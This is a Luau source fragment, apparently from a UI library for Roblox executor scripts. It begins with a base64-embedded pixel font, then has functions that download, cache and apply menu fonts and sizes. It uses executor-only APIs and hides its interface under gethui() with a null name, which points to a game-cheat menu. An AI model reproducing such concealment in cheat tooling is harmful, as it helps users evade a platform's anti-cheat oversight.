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" }

        Library.GetUIFont = function(self, Name)
            if Library.UIFontCache[Name] then
                return Library.UIFontCache[Name]
            end

            local Url = Library.UIFontUrls[Name]
            if not Url and not Library.UIFontLocal[Name] then
                return nil
            end

            local Ok, Result = pcall(function()
                local Id = (Name:gsub("%s+", ""))
                local Embedded = Library.UIFontEmbedded[Name]
                if Embedded then Id ..= "Fix" end -- archivo nuevo: ignora la copia vieja en cache
                local TtfPath = `{Library.Folders.Fonts}/{Id}.ttf`
                local CfgPath = `{Library.Folders.Fonts}/{Id}.font`

                local Valid = false
                if isfile(TtfPath) then
                    local Head = readfile(TtfPath):sub(1, 4)
                    Valid = Head == "\0\1\0\0" or Head == "OTTO" or Head == "true"
                end

                if not Valid and Embedded then
                    writefile(TtfPath, Base64Decode(Embedded))
                elseif not Valid then
                    if not Url then
                        error("font file not found: " .. TtfPath)
                    end

                    local Raw = __pcx_httpget(Url)
                    if Library.UIFontBase64[Name] then
                        Raw = Base64Decode(Raw)
                    end
                    writefile(TtfPath, Raw)
                end

                writefile(CfgPath, HttpService:JSONEncode({
                    name = Id,
                    faces = { { name = "Regular", weight = 400, style = "normal", assetId = getcustomasset(TtfPath) } }
                }))

                return Font.new(getcustomasset(CfgPath), Enum.FontWeight.Regular)
            end)

            if Ok and Result then
                Library.UIFontCache[Name] = Result
                return Result
            end

            return nil
        end

        Library.SetUIFont = function(self, Name)
            local New = Library:GetUIFont(Name)
            if not New then
                return false
            end

            local Old = Library.MenuFont

            local Delta = (Library.UIFontSizeDelta[Name] or 0) - (Library.UIFontSizeDelta[Library.UIFontName] or 0)
            Library.UIFontName = Name
            Library.MenuFont = New
            Library.SubFont = New
            Library.Font = New

            if Library.Holder and Old and (Old.Family ~= New.Family or Old.Weight ~= New.Weight) then
                for _, Holder in {Library.Holder, Library.UnusedHolder, Library.KeyListHolder} do
                    if not Holder then continue end

                    for _, Object in Holder.Instance:GetDescendants() do
                        if Object:IsA("TextLabel") or Object:IsA("TextButton") or Object:IsA("TextBox") then
                            local Face = Object.FontFace
                            if Face.Family == Old.Family and Face.Weight == Old.Weight then
                                Object.FontFace = New
                                Object.TextSize = math.max(8, Object.TextSize + Delta)
                            end
                        end
                    end
                end
            end

            for Object, Data in Library.TextShiftObjects do
                if Object.Parent then
                    Library:ApplyTextShift(Object, Data)
                end
            end

            if Library.KeyList then
                task.defer(function()
                    Library.KeyList:UpdateSize()
                end)
            end

            if Library.QueueRefreshText then Library:QueueRefreshText() end
            Library:RepinToggleTexts()

            return true
        end

        Library.UIFontExtraSize = 0

        Library.SetUIFontSize = function(self, Size)
            local Extra = math.floor(Size + 0.5) - 12
            local Delta = Extra - Library.UIFontExtraSize
            Library.UIFontExtraSize = Extra

            if Delta == 0 or not Library.Holder or not Library.MenuFont then
                return
            end

            local Face0 = Library.MenuFont
            for _, Holder in {Library.Holder, Library.UnusedHolder, Library.KeyListHolder} do
                if not Holder then continue end

                for _, Object in Holder.Instance:GetDescendants() do
                    if Object:IsA("TextLabel") or Object:IsA("TextButton") or Object:IsA("TextBox") then
                        local Face = Object.FontFace
                        if Face.Family == Face0.Family and Face.Weight == Face0.Weight then
                            Object.TextSize = math.max(8, Object.TextSize + Delta)
                        end
                    end
                end
            end

            Library:RepinToggleTexts()

            if Library.KeyList then
                task.defer(function()
                    Library.KeyList:UpdateSize()
                end)
            end
        end
    end

    Library.Holder = Instances:Create("ScreenGui", {
        Parent = gethui(),
        Name = "\0",
        ZIndexBehavior = Enum.ZIndexBehavior.Global,
